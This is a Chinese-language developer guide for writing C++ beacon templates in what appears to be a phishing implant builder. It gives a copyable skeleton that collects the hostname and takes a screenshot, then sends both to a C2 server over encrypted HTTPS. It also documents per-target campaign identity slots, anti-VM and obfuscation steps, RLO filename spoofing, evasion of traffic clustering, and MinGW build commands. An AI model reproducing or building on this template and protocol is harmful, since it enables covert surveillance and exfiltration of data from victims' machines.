# 自定义 C++ EXE 模板指南

> 适用对象：需要编写 / 修改回连信标（Beacon）C++ 模板的开发者。
> 默认模板：`backend/internal/service/postprocess/templates/template_src/beacon_fire_and_forget.cpp`
> 加密库：`backend/internal/service/postprocess/templates/template_src/beacon_crypto.h`

## 1. 模板是什么

模板是一份带占位符的 C++ 源文件。构建 EXE 时（`POST /api/exetools/generate-exe`），
服务端按以下顺序处理：

1. **占位符替换** —— `{{SERVER_IP}}` 等构建期变量（见 §2）
2. **加密库注入** —— 编译器自动写入 `beacon_crypto.h`（替换好公钥）并
   `#include` 到源码头部（模板显式 include 也安全，`#pragma once`）
3. **代码注入** —— `{{STEP_*}}` 标记被后处理步骤替换（见 §3）
4. **MinGW 交叉编译** —— 生成 Windows EXE

**模板作者只需写业务逻辑 + 调用 `beacon::` 接口**。加密、公钥、帧格式、HTTPS
传输全部由库处理——不需要也不应该自己实现任何 RSA / AES / TLS 代码。

## 2. 占位符（构建时替换）

| 占位符 | 含义 | 示例 | 必填 |
|---|---|---|---|
| `{{SERVER_IP}}` | C2 服务器 IP | `203.0.113.1` | ✓ |
| `{{SERVER_PORT}}` | **唯一**回连端口（HTTPS；文件与 JSON 都走这里） | `443` | ✓ |
| `{{PAYLOAD_ID}}` | 32 位 hex 唯一载荷凭证 | `f652f22b70d4846dcd8f877ef1655c31` | ✓ |
| `{{TARGET_LABEL}}` | 目标标识（邮件发送时 = 邮箱） | | 可选 |
| `{{OBFUSCATE_KEY}}` / `{{OBFUSCATE_SALT}}` | 混淆常量（**仅 payload_encrypt 步骤启用时替换**；未启用则构建在 render 阶段报残留占位符错误） | hex | 取决于步骤 |
| `{{BEACON_PUBKEY_N_A/B/E}}` | RSA 公钥 —— **自动注入进库，模板无需引用** | | 自动 |

> 公钥占位符由编译器替换进 `beacon_crypto.h`（拆半字面量，字符串表无完整模数）。
> 模板里不要声明 k0a/k0b 之类的公钥常量。

### 2.1 身份槽（活动发送时的两阶段构建）

活动批量发送时，`{{PAYLOAD_ID}}` 与 `{{TARGET_LABEL}}` 是**唯一**随目标变化的占位符。
服务端不会为每个目标都跑一遍完整编译，而是：

1. **基座构建**（每份配置一次，进程内缓存）：两个身份占位符被渲染成**定长标记槽**
   （`__FTSLOT1_PAYLOAD_ID__…`，64 字节；`__FTSLOT1_TARGET_LABEL__…`，256 字节），
   随源码编译进 `.rdata`，并完成注入步骤与 PhaseBase 后处理（图标 / 资源 / manifest）。
2. **逐目标补丁**：复制基座 → 把该目标的值写入槽内（NUL 结尾、零填充，**二进制长度不变**）→
   只重跑 PhaseTarget 后处理（PDF 捆绑 / 签名 / RLO / ZIP）。PayloadID 在补丁时生成并
   照常写入构建审计，回连凭证校验机制不变。

**模板作者契约（重要）**：两个身份占位符**必须**以 `beacon::slot_value()` 的内联参数形式使用：

```cpp
std::string PAYLOAD_ID = beacon::slot_value("{{PAYLOAD_ID}}");
json += "\"目标标签\": \"" + json_escape(beacon::slot_value("{{TARGET_LABEL}}")) + "\"";
```

原因是在真实 MinGW `-O2` 下，裸字面量用法会被优化器破坏——要么长度被折叠成编译期常量
（`std::string::size()` 与补丁后的实际内容不符），要么整个字面量被常量传播直接消除。
`slot_value` 通过 `volatile` 指针逐字节读取：volatile 读是可观察行为，编译器必须落盘字面量
并在运行期取每一个字节，补丁后的值与真实长度才能被进程看到。

裸用任一身份占位符的模板会**自动回退**为逐目标完整构建，不会报错。

**已知取舍**：`{{OBFUSCATE_KEY}}` / `{{OBFUSCATE_SALT}}` 与 anti_vm 的注入代码在
基座构建时生成一次，同活动的所有目标共享。这些常量本就内嵌于
二进制、可被单个样本提取，共享不降低单样本强度。目标标签超过 255 字节时该目标
单独回退完整构建。

## 3. 注入点（后处理步骤替换）

| 标记 | 位置 | 用途 |
|---|---|---|
| `{{STEP_GLOBALS}}` | 文件顶部（includes 后） | 全局变量 / 常量 |
| `{{STEP_FUNCTIONS}}` | main 前 | 辅助函数 |
| `{{STEP_INIT}}` | main 第一行 | 安全检查，可置 `g_abort = true` |
| `{{STEP_COLLECT}}` | 数据采集后 | 额外数据采集 |
| `{{STEP_JSON_FIELDS}}` | JSON 收尾前 | 额外 JSON 字段 |
| `{{STEP_AFTER_REPORT}}` | 回传后 | 补充动作 |
| `{{STEP_CLEANUP}}` | 退出前 | 清理 |

**必须保留的约定**：
```cpp
bool g_abort = false;
// main 开头：
{{STEP_INIT}}
if (g_abort) return 0;
```

## 4. 回连协议（单 HTTPS 端点，双层加密）

> **所有通信走一个 HTTPS 端口**（`{{SERVER_PORT}}`）。外层是普通 TLS（自签证书，
> 流量形态与常规 HTTPS 一致）；内层是应用层加密帧。协议只认加密帧，明文一律被
> 服务端静默丢弃（fail-closed）。
> **载荷凭证（`载荷ID`）只出现在密文里**——帧头是每次请求的随机 nonce，被动
> 观察者无法凭明文字段聚类受害者。

### 4.1 帧格式（HTTPS POST body，fire-and-forget）

```
0x02 ‖ connNonce(32B hex, 每次请求随机) ‖ type(1B) ‖ body
body = rsa_ct(256B) ‖ nonce(12B) ‖ len(4B 大端明文长度, 作GCM AAD)
       ‖ gcm_ct(含16B tag) ‖ 随机padding→4KB
明文 = session(8B) ‖ seq(8B 大端) ‖ 业务载荷
```

- `type=0x01`：JSON 回传（明文 = `session ‖ seq ‖ 系统信息 JSON`，
  **凭证 = JSON 的 `载荷ID` 字段**）
- `type=0x02`：文件上传（明文 = `session ‖ seq ‖ meta_len(2B大端) ‖ meta_json ‖ 文件字节`，
  `meta_json = {"载荷ID":"...","name":"文件名","category":"白名单类别"}`）
- 无业务响应：发完即走（HTTP 204/503 状态码被忽略）——无私钥 oracle
- `len` 字段 4 字节（截图可达 MB，2 字节会截断溢出）、参与 GCM 认证
- 全程二进制，**禁止 base64**

### 4.2 加密与防重放（库内部完成，模板零代码）

RSA-2048 PKCS#1 v1.5 包装 32 字节随机会话密钥（只用公钥）→ AES-256-GCM 加密载荷。
每次回传独立会话密钥；公钥拆半注入，EXE 内无完整模数。
TLS 层由 WinHTTP 处理（自签证书校验失败时自动旁路重试——服务端身份由帧内的
RSA 包装会话密钥保证，不依赖 PKI）。

明文头部的 `session(8B)+seq(8B)` 是防重放水位：EXE 每次运行生成随机 8 字节
session id，帧序号每帧自增（`beacon_crypto.h` 的 `next_frame_prefix` 生成前缀，
`send_json` / `send_file` 在**加密前**把它拼到明文头部——前缀必须参与加密，拼在
密文外面整帧会被服务端静默丢弃）。服务端把最近接受的 `(session, seq)` 持久化在
构建审计行上
（`last_session` / `last_seq`，条件更新 `ClaimPayloadSequence`）：只有**新 session**
或**同 session 下更大的 seq** 才算推进水位，否则视为重放的捕获帧，在任何记账
之前被丢弃——**服务端重启后依然有效**。同一 EXE 重跑是新 session、seq 从 1
重新起算，天然放行。

### 4.3 存储

服务端把文件存到 `data/evidence/{category}/{payloadID}/{name}`——payloadID 目录
天然绑定归属（payloadID 来自解密后的 meta，伪造不了别人的目录），文件名由 EXE
生成（可预测，JSON 直接引用，无需服务端往返）。

### 4.4 白名单类别

`截图` / `evidence` / `letters`。其它类别被拒绝（防目录创建滥用）。

## 5. 库接口（模板作者视角的全部）

```cpp
#include "beacon_crypto.h"   // 编译器自动注入，模板无需写这行

namespace beacon {
  // 发送 JSON 回传帧（HTTPS POST）。JSON 必须包含 "载荷ID" 字段——那是
  // 服务端校验的凭证（payload_id 参数仅为兼容保留，不上线）。失败返回 false。
  bool send_json(const std::string& payload_id, const std::string& json,
                 const std::string& server_ip, int port);

  // 发送文件帧。载荷凭证写进加密 meta 的 "载荷ID" 字段，服务端按
  // evidence/{category}/{payloadID}/{name} 存储。失败返回 false。
  // 上限 10MB（服务端帧上限 20MB，库内限制更严）；空数据直接失败。
  bool send_file(const std::vector<uint8_t>& data, const std::string& file_name,
                 const std::string& category, const std::string& payload_id,
                 const std::string& server_ip, int port);

  // GDI+ 内存流截图（JPEG），零磁盘写入；失败返回空 vector。
  std::vector<uint8_t> capture_screenshot();

  // 加密 body（rsa_ct‖nonce‖len‖gcm_ct‖pad）。注意：session/seq 前缀与帧头
  // 拼装由 send_json / send_file 内部完成——直接拿它自拼帧不会带前缀，
  // 会被服务端当作非法明文丢弃。
  bool encrypt_payload(const std::string& plaintext, std::string& out);

  // 小工具：随机 hex 字符串（生成文件名用）。
  std::string random_hex(size_t bytes);
}
```

## 6. 最小模板骨架（可直接照抄）

```cpp
#include <string>
#include <vector>

std::string SERVER_IP = "{{SERVER_IP}}";
int SERVER_PORT = {{SERVER_PORT}};
std::string PAYLOAD_ID = "{{PAYLOAD_ID}}";
bool g_abort = false;
{{STEP_GLOBALS}}

{{STEP_FUNCTIONS}}

int main() {
    {{STEP_INIT}}
    if (g_abort) return 0;

    // ── 采集（示例）──
    std::string hostname = "my-host";
    // ... 自己的采集逻辑 ...
    // 注意：不要查第三方公网 IP 回显服务——服务端自己记录来源地址。

    // ── 截图：内存捕获 → 文件帧发送（文件名自生成）──
    std::vector<uint8_t> shot = beacon::capture_screenshot();
    std::string shot_name = "";
    if (!shot.empty()) {
        shot_name = "shot_" + beacon::random_hex(4) + ".jpg";
        beacon::send_file(shot, shot_name, "截图", PAYLOAD_ID, SERVER_IP, SERVER_PORT);
    }

    // ── 组 JSON（中文字段名精确）──
    std::string json = "{";
    json += "\"主机名\": \"" + hostname + "\",";
    json += "\"公网IP\": \"\",";
    json += "\"截图文件\": \"" + shot_name + "\",";
    json += "\"载荷ID\": \"" + PAYLOAD_ID + "\"";
    {{STEP_JSON_FIELDS}}
    json += "}";

    // ── 加密回传（HTTPS 单端点）──
    beacon::send_json(PAYLOAD_ID, json, SERVER_IP, SERVER_PORT);
    {{STEP_CLEANUP}}
    return 0;
}
```

> JSON 字段名必须精确：`主机名` `用户名` `MAC地址` `内网IP` `公网IP` `系统版本`
> `运行时间` `截图路径` `截图文件` `载荷ID`。自定义字段任意加顶层键（自动进
> extra_data）。MAC 地址决定去重。**JSON 的 `载荷ID` 就是回连凭证**，漏写 =
> 服务端静默丢弃。

> **发送顺序**：务必先 `send_file` 再 `send_json`（文件帧先行）。两个帧走独立
> HTTPS 请求、服务端并行处理，JSON 处理时会短暂等待引用的文件落盘（约 3 秒）；
> 若顺序颠倒或截图失败未发文件帧，JSON 里的"截图文件"会被清空。

> **无需任何网络初始化**：WinHTTP/TLS/加密全部由库内部处理，模板里不要写
> socket / WSAStartup / WinHTTP 代码——这是"只调业务接口"的一部分。

## 7. 编译参数

```
x86_64-w64-mingw32-g++ -static -lws2_32 -liphlpapi -lgdiplus -lbcrypt -lole32 -lwinhttp -mwindows -O2 -s
```

服务端固定使用（`beacon/exe_generator.go`）；`-lbcrypt -lole32 -lwinhttp` 由库需要。
`-s` 剥离符号表：`-static` 会把 libstdc++ 归档成员的符号全部带进产物（约 2.6MB），剥离后约 1MB。

## 7.5 内置模板

系统内置一份模板（新建代码模板时可选「重置为默认」取回）：

| 模板 | 说明 |
|---|---|
| **Default Beacon**（`beacon_fire_and_forget`） | 基础版：采集 → 截图 → 加密回连 → 退出 |

模板依赖 `beacon_crypto.h` 库（文件帧 meta 键与 UA 已编译期混淆）。身份槽
`{{PAYLOAD_ID}}` / `{{TARGET_LABEL}}` 在模板里保持明文——这是两阶段构建的契约。

## 8. 三种写法

1. **基于默认模板改**（推荐）：复制 `beacon_fire_and_forget.cpp`，只改采集逻辑 / JSON / 流程，`beacon::` 调用原样保留
2. **LLM 生成**：`POST /api/exetools/generate-code` 的 system prompt 已含回连协议 + `beacon::` 接口规范
3. **全手写**：按 §6 骨架写，只调库接口——禁止自己实现加密

## 9. 验证与排错

```bash
# 1) 本地编译（先手动注入占位符 + include 库）
x86_64-w64-mingw32-g++ -std=c++17 -static -O2 -s -o t.exe t.cpp \
    -lws2_32 -liphlpapi -lgdiplus -lbcrypt -lole32 -lwinhttp -mwindows

# 2) 端到端：构建 → 运行 → 看服务端日志
#    日志 "beacon: resolved callback" = JSON 回传解密成功
#    "beacon: evidence stored" = 文件帧落盘
#    data/evidence/截图/{payloadID}/ 出现文件
```

**常见坑**：

| 现象 | 原因 |
|---|---|
| 构建报"模板未使用 beacon 加密接口" | 模板没调 `beacon::` API（加密回连强制） |
| 无任何日志、无 victim | 加密失败被静默丢弃——检查帧头 0x02 / 帧格式 / 明文 session+seq 前缀 |
| TLS 握手成功但无记录 | `len` 字段错误 / AAD 不一致 / 密钥不匹配 / JSON 漏 `载荷ID` / 明文缺 session+seq 前缀（绕过 `send_*` 自拼帧） |
| 文件没落盘 | category 不在白名单（`截图`/`evidence`/`letters`）或 meta 漏 `载荷ID` |
| 截图不显示 | JSON 里"截图文件"与 send_file 的文件名不一致 |
| 同一 EXE 的第二次回连被丢 | 重放水位：同一 `(session, seq)` 不推进水位的帧按重放丢弃（日志 `dropped replayed frame`）；正常每次运行是新 session，不会触发 |
| 旧 EXE 全部失效 | 服务端换了 `beacon_rsa.pem`（迁移没带私钥）——无法避免 |

**私钥生命周期**：`data/beacon_rsa.pem` 首次启动生成，之后复用；`data/beacon_tls.pem`
（监听器自签证书）同理。换 RSA 密钥 = 所有已投递 EXE 失效。迁移服务器必须带上
这两个文件。
